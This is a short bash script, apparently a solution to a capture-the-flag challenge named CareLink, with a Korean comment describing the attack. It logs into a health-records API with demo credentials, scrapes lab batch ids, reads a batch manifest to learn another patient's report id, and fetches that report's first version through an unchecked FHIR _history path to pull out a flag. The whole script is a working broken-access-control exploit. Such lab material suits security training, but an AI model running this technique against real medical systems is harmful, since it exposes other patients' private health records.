#!/usr/bin/env bash
# CareLink: 배치 manifest로 남의 보고서 id를 얻고, 소유권 검사 없는 _history 경로로 v1을 읽는다.
set -e
B=https://carelink.ctf.schlisa.org
J=$(mktemp)
curl -s -c "$J" -H 'Content-Type: application/json' --data '{"username":"alex.demo","password":"PatientDemo!2026"}' $B/api/login >/dev/null
curl -s -b "$J" "$B/fhir/DiagnosticReport?patient=pt-1001" | grep -o 'BATCH-[0-9-]*'; sleep 1
curl -s -b "$J" $B/api/lab/batches/BATCH-26-071/manifest; echo; sleep 1
curl -s -b "$J" $B/fhir/DiagnosticReport/dr-2048/_history/1 | grep -o 'LISATHON{[^}]*}'
rm -f "$J"
